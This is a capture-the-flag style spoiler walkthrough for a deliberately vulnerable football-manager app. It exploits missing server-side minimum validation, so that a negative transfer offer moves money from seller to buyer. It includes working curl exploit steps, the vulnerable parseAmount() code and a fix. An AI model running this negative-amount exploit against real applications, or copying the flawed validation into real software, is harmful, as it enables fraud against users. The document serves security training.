# Paid to take him (`negative-bid`) — SPOILER

> [!WARNING]
> Spoiler: this is the full solution. Try the in-app hints first.

**Difficulty:** 2★ · **Category:** business-logic · **OWASP:** A06:2025 · **CWE:** CWE-20 (Improper Input Validation), CWE-840 (Business Logic Errors)

## Goal

Complete a transfer offer in which the money flows the wrong way: from the seller to the buyer.

## Walkthrough

All requests use the API at `http://127.0.0.1:3000` (the full stack; use `:3001` for `npm run dev`). You need a buyer and a seller, so register two managers.

1. Register them, and let the seller buy any cheap player:

   ```bash
   B=http://127.0.0.1:3000
   reg() { curl -s $B/api/auth/register -H 'Content-Type: application/json' \
     -d "{\"username\":\"$1\",\"email\":\"$1@example.test\",\"password\":\"negative-1\"}" | jq -r .token; }
   BUYER=$(reg neg_buyer); SELLER=$(reg neg_seller)
   curl -s "$B/api/transfers?status=open&page_size=100" \
     | jq -c '.items | sort_by(.asking_price)[0] | {listing: .id, player: .player.id, asking_price}'
   curl -s -X POST $B/api/transfers/<listing>/buy -H "Authorization: Bearer $SELLER"
   ```

2. **Recon.** The offer form on the player page has `min="1"` and disables its button for anything lower. Ask the API directly what it thinks of a silly amount:

   ```bash
   offer() { curl -s $B/api/offers -H "Authorization: Bearer $BUYER" -H 'Content-Type: application/json' \
     -d "{\"player_id\":<player>,\"amount\":$1}"; }
   offer 99999999999 | jq .error.message
   # "\"amount\" must be a whole number of euros, at most 10000000000"
   ```

   There is a maximum. Nobody mentions a minimum.

3. **Offer a negative amount:**

   ```bash
   OFFER=$(offer -50000000 | jq .id)
   ```

4. **Accept it as the seller**, on the *Offers* page or with the API:

   ```bash
   curl -s -X POST $B/api/offers/$OFFER/accept -H "Authorization: Bearer $SELLER" | jq .budget
   curl -s $B/api/me -H "Authorization: Bearer $BUYER" | jq .budget      # 150000000
   ```

   The buyer has the player *and* €50M of the seller's money. Nothing checks that the seller can afford it, so a larger amount leaves the seller in debt.

You control both managers here. In a real attack the seller has to be talked into it (the amount is shown, but a minus sign is easy to miss) or not asked at all: see `csrf-accept-offer`.

## Why it works

`parseAmount()` in `apps/api/src/routes/offers.ts` checks the type and the upper limit only:

```ts
// VULN(negative-bid)
if (typeof v !== 'number' || !Number.isSafeInteger(v) || v > MAX_OFFER_AMOUNT) {
  throw badRequest(/* ... */);
}
```

The €1 minimum exists only in the browser, where the attacker is in charge. The database once had `CHECK (amount > 0)`, but migration `007_offer_amount_check.sql` removed it, trusting the API to enforce the rule.

Every later step then does the right thing with the wrong number:

- *Can the buyer afford it?* `budget < -50000000` is false, so yes.
- *Charge the buyer:* `budget - (-50000000)` adds 50M.
- *Pay the seller:* `budget + (-50000000)` takes 50M away.

The solve fires when an offer with an amount below zero is accepted.

## How to fix it

Validate both ends of the range on the server:

```ts
if (typeof v !== 'number' || !Number.isSafeInteger(v) || v < 1 || v > MAX_OFFER_AMOUNT) {
  throw badRequest(`"amount" must be a whole number of euros between 1 and ${MAX_OFFER_AMOUNT}`, 'VALIDATION_ERROR');
}
```

and put the constraint back, so that one forgotten check is not enough:

```sql
ALTER TABLE transfer_offers ADD CONSTRAINT transfer_offers_amount_check CHECK (amount > 0);
```

General guidance:

- Client-side limits are a convenience for honest users, never a control.
- For every quantity, price or amount, ask what happens at zero, below zero and at the maximum.
- Keep invariants ("money only flows from buyer to seller") as close to the data as possible.

## References

- OWASP Top 10:2025: <https://owasp.org/Top10/2025/>
- CWE-20: Improper Input Validation: <https://cwe.mitre.org/data/definitions/20.html>
- PortSwigger Web Security Academy — Business logic vulnerabilities: <https://portswigger.net/web-security/logic-flaws>
